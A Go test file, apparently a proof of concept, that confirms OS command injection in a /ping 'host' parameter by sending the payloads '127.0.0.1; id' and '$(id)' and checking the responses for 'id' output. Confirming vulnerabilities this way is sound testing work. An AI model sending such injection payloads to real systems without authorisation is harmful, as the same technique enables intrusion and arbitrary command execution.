package poc

import (
	"net/url"
	"strings"
	"testing"
)

// TestCommandInjectionPing verifies OS command injection in the /ping?host
// parameter using only the benign 'id' command.
func TestCommandInjectionPing(t *testing.T) {
	base := targetBase(t)
	ping := base + "/ping"

	baseline := do(t, "GET", ping+"?"+url.Values{"host": {"127.0.0.1"}}.Encode(), nil)
	saveEvidence(t, "cmdi_baseline", baseline)

	semicolon := do(t, "GET", ping+"?"+url.Values{"host": {"127.0.0.1; id"}}.Encode(), nil)
	saveEvidence(t, "cmdi_semicolon_id", semicolon)

	subshell := do(t, "GET", ping+"?"+url.Values{"host": {"$(id)"}}.Encode(), nil)
	saveEvidence(t, "cmdi_subshell_id", subshell)

	if baseline.status != 200 {
		t.Fatalf("baseline status = %d, want 200", baseline.status)
	}
	if !strings.Contains(baseline.body, "127.0.0.1") {
		t.Fatalf("baseline did not echo host: %q", baseline.body)
	}
	if strings.Contains(baseline.body, "uid=") {
		t.Fatalf("baseline unexpectedly contains command output: %q", baseline.body)
	}

	if !strings.Contains(semicolon.body, "uid=") {
		t.Fatalf("semicolon payload did not execute 'id': %q", semicolon.body)
	}
	if !strings.Contains(semicolon.body, "127.0.0.1") {
		t.Fatalf("semicolon payload did not echo host before command output: %q", semicolon.body)
	}

	if !strings.Contains(subshell.body, "uid=") {
		t.Fatalf("subshell payload did not execute 'id': %q", subshell.body)
	}

	t.Logf("command injection confirmed: baseline=%q semicolon=%q subshell=%q",
		baseline.body, semicolon.body, subshell.body)
}

